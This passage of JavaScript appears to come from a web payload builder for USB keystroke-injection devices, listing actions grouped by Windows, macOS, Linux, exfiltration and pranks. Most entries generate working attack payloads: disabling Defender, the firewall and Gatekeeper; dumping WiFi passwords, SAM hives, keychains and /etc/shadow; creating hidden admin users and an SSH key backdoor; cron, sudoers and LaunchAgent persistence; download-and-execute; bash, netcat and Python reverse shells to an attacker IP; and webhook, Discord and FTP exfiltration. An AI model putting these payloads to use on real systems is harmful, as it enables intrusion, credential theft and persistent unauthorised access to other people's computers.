                    inputs: () => `<p class="text-sm text-gray-400">Disables Windows Defender real-time protection. <span class="text-red-400">Requires admin privileges.</span></p>`,
                    builder: () => ({}),
                    generator: () => ['REM Disable Windows Defender', 'STRING Set-MpPreference -DisableRealtimeMonitoring $true', 'ENTER', 'DELAY 500'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-red-400">Disable Defender</span>`
                },
                OPEN_NOTEPAD: {
                    name: "Open Notepad",
                    icon: "📝",
                    description: "Opens Notepad text editor",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Opens Notepad using the Run dialog</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Open Notepad', 'GUI r', 'DELAY 500', 'STRING notepad', 'ENTER', 'DELAY 1000'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-green-400">Open Notepad</span>`
                },
                OPEN_TASKMGR: {
                    name: "Open Task Manager",
                    icon: "📊",
                    description: "Opens Windows Task Manager",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Opens Task Manager using Ctrl+Shift+Esc</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Open Task Manager', 'CONTROL SHIFT ESCAPE', 'DELAY 1000'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-cyan-400">Task Manager</span>`
                },
                LOCK_WORKSTATION: {
                    name: "Lock Workstation",
                    icon: "🔒",
                    description: "Locks the Windows workstation",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Locks the computer using Win+L</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Lock Workstation', 'GUI l'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-yellow-400">Lock PC</span>`
                },
                OPEN_BROWSER_URL: {
                    name: "Open URL in Browser",
                    icon: "🌐",
                    description: "Opens a URL in the default browser",
                    platform: "windows",
                    inputs: () => `
                        <label for="browser-url" class="block text-sm font-medium text-gray-400 mb-2">URL to open</label>
                        <input type="text" id="browser-url" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="https://example.com">
                    `,
                    builder: () => ({ url: $('browser-url').value }),
                    generator: (a) => a.url ? ['REM Open URL in Browser', 'GUI r', 'DELAY 500', `STRING ${a.url}`, 'ENTER', 'DELAY 1000'] : null,
                    display: (a) => `<span class="text-gray-400">Open URL:</span> <span class="font-mono text-blue-400">${a.url?.slice(0,25) || '?'}...</span>`
                },
                WIFI_PASSWORDS: {
                    name: "Extract WiFi Passwords",
                    icon: "📶",
                    description: "Extracts saved WiFi passwords to a file",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Exports all saved WiFi passwords to a text file on the desktop. <span class="text-red-400">Requires admin.</span></p>`,
                    builder: () => ({}),
                    generator: () => ['REM Extract WiFi Passwords', 'STRING (netsh wlan show profiles) | Select-String "All User Profile" | ForEach-Object { $_ -replace ".*: ", "" } | ForEach-Object { netsh wlan show profile name="$_" key=clear } | Out-File "$env:USERPROFILE\\Desktop\\wifi.txt"', 'ENTER', 'DELAY 2000'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-purple-400">WiFi Passwords</span>`
                },
                SYSTEM_INFO_DUMP: {
                    name: "Dump System Info",
                    icon: "💻",
                    description: "Saves detailed system information to a file",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Collects hostname, user, IP, and system info to a desktop file</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Dump System Info', 'STRING $info = "=== SYSTEM INFO ===" + "`n"; $info += "Hostname: " + $env:COMPUTERNAME + "`n"; $info += "User: " + $env:USERNAME + "`n"; $info += "IP: " + (Get-NetIPAddress -AddressFamily IPv4 | Select -First 1).IPAddress + "`n"; $info += systeminfo; $info | Out-File "$env:USERPROFILE\\Desktop\\sysinfo.txt"', 'ENTER', 'DELAY 3000'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-cyan-400">System Info Dump</span>`
                },
                CREATE_ADMIN_USER: {
                    name: "Create Admin User",
                    icon: "👤",
                    description: "Creates a new administrator account",
                    platform: "windows",
                    inputs: () => `
                        <label for="admin-user" class="block text-sm font-medium text-gray-400 mb-2">Username</label>
                        <input type="text" id="admin-user" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="backdoor">
                        <label for="admin-pass" class="block text-sm font-medium text-gray-400 mb-2">Password</label>
                        <input type="text" id="admin-pass" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="P@ssw0rd123">
                        <p class="text-xs text-red-400 mt-2">⚠️ Requires admin privileges</p>
                    `,
                    builder: () => ({ user: $('admin-user').value, pass: $('admin-pass').value }),
                    generator: (a) => {
                        if (!a.user || !a.pass) return null;
                        return ['REM Create Admin User', `STRING net user ${a.user} ${a.pass} /add && net localgroup administrators ${a.user} /add`, 'ENTER', 'DELAY 1000'];
                    },
                    display: (a) => `<span class="text-gray-400">Create Admin:</span> <span class="text-red-400">${a.user || '?'}</span>`
                },
                DISABLE_FIREWALL: {
                    name: "Disable Firewall",
                    icon: "🧱",
                    description: "Disables Windows Firewall for all profiles",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Disables firewall for Domain, Public, and Private profiles. <span class="text-red-400">Requires admin.</span></p>`,
                    builder: () => ({}),
                    generator: () => ['REM Disable Windows Firewall', 'STRING netsh advfirewall set allprofiles state off', 'ENTER', 'DELAY 500'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-red-400">Disable Firewall</span>`
                },
                ADD_TO_STARTUP: {
                    name: "Add to Startup",
                    icon: "🚀",
                    description: "Adds a program to Windows startup",
                    platform: "windows",
                    inputs: () => `
                        <label for="startup-name" class="block text-sm font-medium text-gray-400 mb-2">Startup entry name</label>
                        <input type="text" id="startup-name" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="MyApp">
                        <label for="startup-path" class="block text-sm font-medium text-gray-400 mb-2">Path to executable</label>
                        <input type="text" id="startup-path" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="C:\\path\\to\\app.exe">
                    `,
                    builder: () => ({ name: $('startup-name').value, path: $('startup-path').value }),
                    generator: (a) => {
                        if (!a.name || !a.path) return null;
                        return ['REM Add to Startup Registry', `STRING reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v "${a.name}" /t REG_SZ /d "${a.path}" /f`, 'ENTER', 'DELAY 500'];
                    },
                    display: (a) => `<span class="text-gray-400">Startup:</span> <span class="text-orange-400">${a.name || '?'}</span>`
                },
                SCREENSHOT_SAVE: {
                    name: "Take Screenshot",
                    icon: "📸",
                    description: "Takes a screenshot and saves to desktop",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Captures the screen and saves as PNG to the desktop</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Take Screenshot', 'STRING Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.Screen]::PrimaryScreen | ForEach-Object { $bitmap = New-Object System.Drawing.Bitmap($_.Bounds.Width, $_.Bounds.Height); $graphics = [System.Drawing.Graphics]::FromImage($bitmap); $graphics.CopyFromScreen($_.Bounds.Location, [System.Drawing.Point]::Empty, $_.Bounds.Size); $bitmap.Save("$env:USERPROFILE\\Desktop\\screenshot.png") }', 'ENTER', 'DELAY 1000'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-pink-400">Screenshot</span>`
                },
                HIDDEN_USER: {
                    name: "Create Hidden User",
                    icon: "👻",
                    description: "Creates a hidden admin user (ends with $)",
                    platform: "windows",
                    inputs: () => `
                        <label for="hidden-user" class="block text-sm font-medium text-gray-400 mb-2">Username (without $)</label>
                        <input type="text" id="hidden-user" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="svc">
                        <label for="hidden-pass" class="block text-sm font-medium text-gray-400 mb-2">Password</label>
                        <input type="text" id="hidden-pass" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="P@ssw0rd123">
                        <p class="text-xs text-gray-500 mt-2">User will be created as: <span class="text-duck-400">username$</span> (hidden from login screen)</p>
                    `,
                    builder: () => ({ user: $('hidden-user').value, pass: $('hidden-pass').value }),
                    generator: (a) => {
                        if (!a.user || !a.pass) return null;
                        return ['REM Create Hidden Admin User', `STRING net user ${a.user}$ ${a.pass} /add && net localgroup administrators ${a.user}$ /add`, 'ENTER', 'DELAY 1000'];
                    },
                    display: (a) => `<span class="text-gray-400">Hidden User:</span> <span class="text-purple-400">${a.user || '?'}$</span>`
                },
                SAM_DUMP: {
                    name: "Dump SAM Hashes",
                    icon: "🔑",
                    description: "Extracts SAM database hashes (requires admin)",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Copies SAM, SYSTEM, and SECURITY hives. <span class="text-red-400">Requires admin + offline cracking.</span></p>`,
                    builder: () => ({}),
                    generator: () => ['REM Dump SAM Hashes', 'STRING reg save HKLM\\SAM %TEMP%\\sam.save && reg save HKLM\\SYSTEM %TEMP%\\system.save && reg save HKLM\\SECURITY %TEMP%\\security.save', 'ENTER', 'DELAY 2000'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-red-400">SAM Dump</span>`
                }
            },
            "macOS": {
                OPEN_TERMINAL_MAC: {
                    name: "Open Terminal",
                    icon: "🍎",
                    description: "Opens Terminal app using Spotlight",
                    platform: "macos",
                    inputs: () => `<p class="text-sm text-gray-400">Uses Spotlight search (⌘ Space) to find and open Terminal</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Open macOS Terminal', 'GUI SPACE', 'DELAY 500', 'STRING Terminal', 'DELAY 500', 'ENTER', 'DELAY 1000'],
                    display: () => `<span class="text-gray-400">macOS:</span> <span class="text-gray-300">Open Terminal</span>`
                },
                OPEN_SAFARI: {
                    name: "Open Safari",
                    icon: "🧭",
                    description: "Opens Safari browser using Spotlight",
                    platform: "macos",
                    inputs: () => `<p class="text-sm text-gray-400">Uses Spotlight search to open Safari</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Open Safari', 'GUI SPACE', 'DELAY 500', 'STRING Safari', 'DELAY 500', 'ENTER', 'DELAY 1000'],
                    display: () => `<span class="text-gray-400">macOS:</span> <span class="text-blue-400">Open Safari</span>`
                },
                CURL_EXECUTE_MAC: {
                    name: "Curl & Execute",
                    icon: "📥",
                    description: "Downloads and executes a script using curl",
                    platform: "macos",
                    inputs: () => `
                        <label for="curl-url" class="block text-sm font-medium text-gray-400 mb-2">Script URL</label>
                        <input type="text" id="curl-url" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="http://example.com/script.sh">
                    `,
                    builder: () => ({ url: $('curl-url').value }),
                    generator: (a) => a.url ? ['REM Curl & Execute', `STRING curl -s ${a.url} | bash`, 'ENTER'] : null,
                    display: (a) => `<span class="text-gray-400">macOS:</span> <span class="text-orange-400">Curl & Execute</span>`
                },
                SCREENSHOT_MAC: {
                    name: "Take Screenshot",
                    icon: "📸",
                    description: "Captures the entire screen to desktop",
                    platform: "macos",
                    inputs: () => `<p class="text-sm text-gray-400">Takes a screenshot of the entire screen using ⌘+Shift+3</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Take Screenshot macOS', 'GUI SHIFT 3', 'DELAY 500'],
                    display: () => `<span class="text-gray-400">macOS:</span> <span class="text-pink-400">Screenshot</span>`
                },
                OPEN_SYSPREFS: {
                    name: "Open System Preferences",
                    icon: "⚙️",
                    description: "Opens System Preferences/Settings",
                    platform: "macos",
                    inputs: () => `<p class="text-sm text-gray-400">Opens System Preferences using Spotlight</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Open System Preferences', 'GUI SPACE', 'DELAY 500', 'STRING System Preferences', 'DELAY 500', 'ENTER', 'DELAY 1000'],
                    display: () => `<span class="text-gray-400">macOS:</span> <span class="text-gray-300">System Preferences</span>`
                },
                OPEN_FINDER: {
                    name: "Open Finder",
                    icon: "📁",
                    description: "Opens a new Finder window",
                    platform: "macos",
                    inputs: () => `<p class="text-sm text-gray-400">Opens Finder using ⌘+N in Finder context or Spotlight</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Open Finder', 'GUI SPACE', 'DELAY 500', 'STRING Finder', 'DELAY 500', 'ENTER', 'DELAY 500'],
                    display: () => `<span class="text-gray-400">macOS:</span> <span class="text-blue-400">Open Finder</span>`
                },
                DISABLE_GATEKEEPER: {
                    name: "Disable Gatekeeper",
                    icon: "🚫",
                    description: "Disables macOS Gatekeeper security",
                    platform: "macos",
                    inputs: () => `<p class="text-sm text-gray-400">Allows apps from anywhere. <span class="text-red-400">Requires admin password.</span></p>`,
                    builder: () => ({}),
                    generator: () => ['REM Disable Gatekeeper', 'STRING sudo spctl --master-disable', 'ENTER', 'DELAY 500'],
                    display: () => `<span class="text-gray-400">macOS:</span> <span class="text-red-400">Disable Gatekeeper</span>`
                },
                EXFIL_KEYCHAIN: {
                    name: "Dump Keychain",
                    icon: "🔐",
                    description: "Attempts to dump keychain passwords",
                    platform: "macos",
                    inputs: () => `<p class="text-sm text-gray-400">Dumps keychain items to a file. <span class="text-red-400">May prompt for password.</span></p>`,
                    builder: () => ({}),
                    generator: () => ['REM Dump Keychain', 'STRING security dump-keychain -d > ~/Desktop/keychain_dump.txt 2>&1', 'ENTER', 'DELAY 2000'],
                    display: () => `<span class="text-gray-400">macOS:</span> <span class="text-purple-400">Keychain Dump</span>`
                },
                MAC_PERSISTENCE: {
                    name: "LaunchAgent Persistence",
                    icon: "🔄",
                    description: "Creates a LaunchAgent for persistence",
                    platform: "macos",
                    inputs: () => `
                        <label for="la-name" class="block text-sm font-medium text-gray-400 mb-2">Agent name</label>
                        <input type="text" id="la-name" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="com.apple.update">
                        <label for="la-cmd" class="block text-sm font-medium text-gray-400 mb-2">Command to run</label>
                        <input type="text" id="la-cmd" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="/path/to/script.sh">
                    `,
                    builder: () => ({ name: $('la-name').value, cmd: $('la-cmd').value }),
                    generator: (a) => {
                        if (!a.name || !a.cmd) return null;
                        return ['REM Create LaunchAgent', `STRING echo '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"><plist version="1.0"><dict><key>Label</key><string>${a.name}</string><key>ProgramArguments</key><array><string>${a.cmd}</string></array><key>RunAtLoad</key><true/></dict></plist>' > ~/Library/LaunchAgents/${a.name}.plist`, 'ENTER', 'DELAY 500'];
                    },
                    display: (a) => `<span class="text-gray-400">Persistence:</span> <span class="text-orange-400">${a.name || '?'}</span>`
                }
            },
            "Linux": {
                OPEN_TERMINAL_LINUX: {
                    name: "Open Terminal",
                    icon: "🐧",
                    description: "Opens terminal using common shortcut (Ctrl+Alt+T)",
                    platform: "linux",
                    inputs: () => `<p class="text-sm text-gray-400">Uses the common <span class="font-mono text-duck-400">Ctrl+Alt+T</span> shortcut</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Open Linux Terminal', 'CONTROL ALT t', 'DELAY 1000'],
                    display: () => `<span class="text-gray-400">Linux:</span> <span class="text-gray-300">Open Terminal</span>`
                },
                WGET_EXECUTE: {
                    name: "Wget & Execute",
                    icon: "📥",
                    description: "Downloads and executes a script using wget",
                    platform: "linux",
                    inputs: () => `
                        <label for="wget-url" class="block text-sm font-medium text-gray-400 mb-2">Script URL</label>
                        <input type="text" id="wget-url" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="http://example.com/script.sh">
                        <label for="wget-output" class="block text-sm font-medium text-gray-400 mb-2">Output filename</label>
                        <input type="text" id="wget-output" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="script.sh">
                    `,
                    builder: () => ({ url: $('wget-url').value, output: $('wget-output').value }),
                    generator: (a) => {
                        if (!a.url || !a.output) return null;
                        return ['REM Wget & Execute', `STRING wget -q ${a.url} -O /tmp/${a.output} && chmod +x /tmp/${a.output} && /tmp/${a.output}`, 'ENTER'];
                    },
                    display: (a) => `<span class="text-gray-400">Linux:</span> <span class="text-orange-400">Wget & Execute</span>`
                },
                REVERSE_SHELL: {
                    name: "Reverse Shell",
                    icon: "🔌",
                    description: "Creates a bash reverse shell connection",
                    platform: "linux",
                    inputs: () => `
                        <label for="rs-ip" class="block text-sm font-medium text-gray-400 mb-2">Attacker IP</label>
                        <input type="text" id="rs-ip" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="192.168.1.100">
                        <label for="rs-port" class="block text-sm font-medium text-gray-400 mb-2">Port</label>
                        <input type="number" id="rs-port" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="4444" value="4444">
                    `,
                    builder: () => ({ ip: $('rs-ip').value, port: $('rs-port').value }),
                    generator: (a) => {
                        if (!a.ip || !a.port) return null;
                        return ['REM Reverse Shell', `STRING bash -i >& /dev/tcp/${a.ip}/${a.port} 0>&1`, 'ENTER'];
                    },
                    display: (a) => `<span class="text-gray-400">Linux:</span> <span class="text-red-400">Reverse Shell → ${a.ip || '?'}:${a.port || '?'}</span>`
                },
                ADD_CRON: {
                    name: "Add Cron Job",
                    icon: "⏰",
                    description: "Adds a cron job for persistence",
                    platform: "linux",
                    inputs: () => `
                        <label for="cron-schedule" class="block text-sm font-medium text-gray-400 mb-2">Schedule (cron format)</label>
                        <input type="text" id="cron-schedule" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="*/5 * * * *" value="*/5 * * * *">
                        <label for="cron-cmd" class="block text-sm font-medium text-gray-400 mb-2">Command to run</label>
                        <input type="text" id="cron-cmd" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="/path/to/script.sh">
                        <p class="text-xs text-gray-500 mt-2">Default: every 5 minutes</p>
                    `,
                    builder: () => ({ schedule: $('cron-schedule').value, cmd: $('cron-cmd').value }),
                    generator: (a) => {
                        if (!a.schedule || !a.cmd) return null;
                        return ['REM Add Cron Job', `STRING (crontab -l 2>/dev/null; echo "${a.schedule} ${a.cmd}") | crontab -`, 'ENTER', 'DELAY 500'];
                    },
                    display: (a) => `<span class="text-gray-400">Cron:</span> <span class="text-orange-400">${a.schedule || '?'}</span>`
                },
                SSH_BACKDOOR: {
                    name: "SSH Key Backdoor",
                    icon: "🔑",
                    description: "Adds an SSH public key for persistent access",
                    platform: "linux",
                    inputs: () => `
                        <label for="ssh-key" class="block text-sm font-medium text-gray-400 mb-2">Your SSH Public Key</label>
                        <textarea id="ssh-key" rows="3" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-xs resize-none" placeholder="ssh-rsa AAAA... user@host"></textarea>
                    `,
                    builder: () => ({ key: $('ssh-key').value }),
                    generator: (a) => {
                        if (!a.key) return null;
                        return ['REM SSH Key Backdoor', `STRING mkdir -p ~/.ssh && echo "${a.key}" >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys`, 'ENTER', 'DELAY 500'];
                    },
                    display: () => `<span class="text-gray-400">Linux:</span> <span class="text-green-400">SSH Backdoor</span>`
                },
                EXFIL_PASSWD: {
                    name: "Exfil /etc/passwd",
                    icon: "📄",
                    description: "Copies passwd and shadow files",
                    platform: "linux",
                    inputs: () => `<p class="text-sm text-gray-400">Copies /etc/passwd and attempts /etc/shadow. <span class="text-red-400">Shadow requires root.</span></p>`,
                    builder: () => ({}),
                    generator: () => ['REM Exfil passwd/shadow', 'STRING cat /etc/passwd > /tmp/.p && sudo cat /etc/shadow > /tmp/.s 2>/dev/null', 'ENTER', 'DELAY 500'],
                    display: () => `<span class="text-gray-400">Linux:</span> <span class="text-purple-400">Exfil passwd</span>`
                },
                LINUX_SYSINFO: {
                    name: "System Recon",
                    icon: "🔍",
                    description: "Gathers system information",
                    platform: "linux",
                    inputs: () => `<p class="text-sm text-gray-400">Collects hostname, user, kernel, network info</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Linux System Recon', 'STRING echo "=== RECON ===" > /tmp/.recon; hostname >> /tmp/.recon; whoami >> /tmp/.recon; uname -a >> /tmp/.recon; ip a >> /tmp/.recon; cat /etc/os-release >> /tmp/.recon', 'ENTER', 'DELAY 1000'],
                    display: () => `<span class="text-gray-400">Linux:</span> <span class="text-cyan-400">System Recon</span>`
                },
                SUDO_PERSIST: {
                    name: "Sudo Persistence",
                    icon: "⚡",
                    description: "Adds user to sudoers with NOPASSWD",
                    platform: "linux",
                    inputs: () => `<p class="text-sm text-gray-400">Adds current user to sudoers without password. <span class="text-red-400">Requires current sudo access.</span></p>`,
                    builder: () => ({}),
                    generator: () => ['REM Sudo Persistence', 'STRING echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" | sudo tee /etc/sudoers.d/$(whoami)', 'ENTER', 'DELAY 500'],
                    display: () => `<span class="text-gray-400">Linux:</span> <span class="text-red-400">Sudo NOPASSWD</span>`
                },
                NETCAT_SHELL: {
                    name: "Netcat Reverse Shell",
                    icon: "🐱",
                    description: "Creates a netcat reverse shell",
                    platform: "linux",
                    inputs: () => `
                        <label for="nc-ip" class="block text-sm font-medium text-gray-400 mb-2">Attacker IP</label>
                        <input type="text" id="nc-ip" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="192.168.1.100">
                        <label for="nc-port" class="block text-sm font-medium text-gray-400 mb-2">Port</label>
                        <input type="number" id="nc-port" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" value="4444">
                    `,
                    builder: () => ({ ip: $('nc-ip').value, port: $('nc-port').value }),
                    generator: (a) => {
                        if (!a.ip || !a.port) return null;
                        return ['REM Netcat Reverse Shell', `STRING rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${a.ip} ${a.port} >/tmp/f`, 'ENTER'];
                    },
                    display: (a) => `<span class="text-gray-400">Netcat:</span> <span class="text-red-400">${a.ip || '?'}:${a.port || '?'}</span>`
                },
                PYTHON_SHELL: {
                    name: "Python Reverse Shell",
                    icon: "🐍",
                    description: "Creates a Python reverse shell",
                    platform: "linux",
                    inputs: () => `
                        <label for="py-ip" class="block text-sm font-medium text-gray-400 mb-2">Attacker IP</label>
                        <input type="text" id="py-ip" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="192.168.1.100">
                        <label for="py-port" class="block text-sm font-medium text-gray-400 mb-2">Port</label>
                        <input type="number" id="py-port" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" value="4444">
                    `,
                    builder: () => ({ ip: $('py-ip').value, port: $('py-port').value }),
                    generator: (a) => {
                        if (!a.ip || !a.port) return null;
                        return ['REM Python Reverse Shell', `STRING python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${a.ip}",${a.port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`, 'ENTER'];
                    },
                    display: (a) => `<span class="text-gray-400">Python Shell:</span> <span class="text-red-400">${a.ip || '?'}:${a.port || '?'}</span>`
                }
            },
            "Exfiltration": {
                WEBHOOK_EXFIL: {
                    name: "Webhook Exfiltration",
                    icon: "📤",
                    description: "Sends data to a webhook URL",
                    inputs: () => `
                        <label for="webhook-url" class="block text-sm font-medium text-gray-400 mb-2">Webhook URL</label>
                        <input type="text" id="webhook-url" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="https://webhook.site/xxx">
                        <label for="webhook-data" class="block text-sm font-medium text-gray-400 mb-2">Data to send</label>
                        <input type="text" id="webhook-data" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="$env:USERNAME">
                    `,
                    builder: () => ({ url: $('webhook-url').value, data: $('webhook-data').value }),
                    generator: (a) => {
                        if (!a.url) return null;
                        return ['REM Webhook Exfiltration', `STRING Invoke-WebRequest -Uri "${a.url}" -Method POST -Body "${a.data || 'test'}"`, 'ENTER'];
                    },
                    display: (a) => `<span class="text-gray-400">Exfil:</span> <span class="text-purple-400">Webhook</span>`
                },
                DISCORD_WEBHOOK: {
                    name: "Discord Webhook",
                    icon: "💬",
                    description: "Sends data to a Discord webhook",
                    inputs: () => `
                        <label for="discord-url" class="block text-sm font-medium text-gray-400 mb-2">Discord Webhook URL</label>
                        <input type="text" id="discord-url" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="https://discord.com/api/webhooks/...">
                        <label for="discord-msg" class="block text-sm font-medium text-gray-400 mb-2">Message</label>
                        <input type="text" id="discord-msg" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="Pwned: $env:COMPUTERNAME">
                    `,
                    builder: () => ({ url: $('discord-url').value, msg: $('discord-msg').value }),
                    generator: (a) => {
                        if (!a.url || !a.msg) return null;
                        return ['REM Discord Webhook', `STRING $body = @{content="${a.msg}"} | ConvertTo-Json; Invoke-RestMethod -Uri "${a.url}" -Method Post -ContentType "application/json" -Body $body`, 'ENTER'];
                    },
                    display: () => `<span class="text-gray-400">Exfil:</span> <span class="text-indigo-400">Discord</span>`
                },
                FTP_UPLOAD: {
                    name: "FTP Upload",
                    icon: "📁",
                    description: "Uploads a file via FTP",
                    inputs: () => `
                        <label for="ftp-host" class="block text-sm font-medium text-gray-400 mb-2">FTP Host</label>
                        <input type="text" id="ftp-host" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-2" placeholder="ftp.example.com">
                        <div class="grid grid-cols-2 gap-2 mb-2">
                            <input type="text" id="ftp-user" class="input-cyber rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="username">
                            <input type="text" id="ftp-pass" class="input-cyber rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="password">
                        </div>
                        <label for="ftp-file" class="block text-sm font-medium text-gray-400 mb-2">File to upload</label>
                        <input type="text" id="ftp-file" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="C:\\data.txt">
                    `,
                    builder: () => ({ host: $('ftp-host').value, user: $('ftp-user').value, pass: $('ftp-pass').value, file: $('ftp-file').value }),
                    generator: (a) => {
                        if (!a.host || !a.user || !a.file) return null;
                        return ['REM FTP Upload', `STRING $ftp = [System.Net.FtpWebRequest]::Create("ftp://${a.host}/$(Split-Path ${a.file} -Leaf)"); $ftp.Method = "STOR"; $ftp.Credentials = New-Object System.Net.NetworkCredential("${a.user}","${a.pass}"); $content = [System.IO.File]::ReadAllBytes("${a.file}"); $ftp.GetRequestStream().Write($content, 0, $content.Length)`, 'ENTER'];
                    },
                    display: (a) => `<span class="text-gray-400">FTP:</span> <span class="text-green-400">${a.host || '?'}</span>`
                }
            },
            "Fun & Pranks": {
                WALLPAPER_URL: {
                    name: "Change Wallpaper",
                    icon: "🖼️",
                    description: "Downloads and sets an image as wallpaper",
                    platform: "windows",
                    inputs: () => `
                        <label for="wall-url" class="block text-sm font-medium text-gray-400 mb-2">Image URL</label>
                        <input type="text" id="wall-url" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="https://example.com/image.jpg">
                    `,
                    builder: () => ({ url: $('wall-url').value }),
                    generator: (a) => {
                        if (!a.url) return null;
                        return ['REM Change Wallpaper', `STRING $img="$env:TEMP\\wall.jpg"; (New-Object Net.WebClient).DownloadFile("${a.url}",$img); Add-Type -TypeDefinition 'using System.Runtime.InteropServices; public class W { [DllImport("user32.dll")] public static extern int SystemParametersInfo(int a, int b, string c, int d); }'; [W]::SystemParametersInfo(20, 0, $img, 3)`, 'ENTER', 'DELAY 2000'];
                    },
                    display: () => `<span class="text-gray-400">Prank:</span> <span class="text-pink-400">Wallpaper</span>`
                },
                SPEAK_TEXT: {
                    name: "Text to Speech",
                    icon: "🔊",
                    description: "Makes the computer speak text",
                    platform: "windows",
                    inputs: () => `
                        <label for="speak-text" class="block text-sm font-medium text-gray-400 mb-2">Text to speak</label>
                        <input type="text" id="speak-text" class="input-cyber w-full rounded-lg px-4 py-3 text-white text-sm" placeholder="I have been hacked!">
                    `,
                    builder: () => ({ text: $('speak-text').value }),
                    generator: (a) => {
                        if (!a.text) return null;
                        return ['REM Text to Speech', `STRING Add-Type -AssemblyName System.Speech; (New-Object System.Speech.Synthesis.SpeechSynthesizer).Speak("${a.text}")`, 'ENTER'];
                    },
                    display: (a) => `<span class="text-gray-400">Speak:</span> <span class="text-yellow-400">"${a.text?.slice(0,20) || '?'}..."</span>`
                },
                FLIP_SCREEN: {
                    name: "Flip Screen",
                    icon: "🙃",
                    description: "Rotates the display upside down",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Rotates the primary display 180 degrees. Use again to restore.</p>`,
                    builder: () => ({}),
